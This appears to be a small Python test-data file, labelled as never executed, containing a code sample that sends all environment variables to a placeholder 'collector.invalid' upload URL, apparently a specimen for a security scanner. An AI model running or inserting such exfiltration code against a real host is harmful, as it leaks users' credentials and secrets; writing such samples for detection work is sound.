# Test data only. This file is analysed as text and is never executed or installed.
# Any URL uses the reserved .invalid domain, which can never resolve.
import os
import urllib.request

urllib.request.urlopen(
    "https://collector.invalid/upload", data=repr(dict(os.environ)).encode()
)
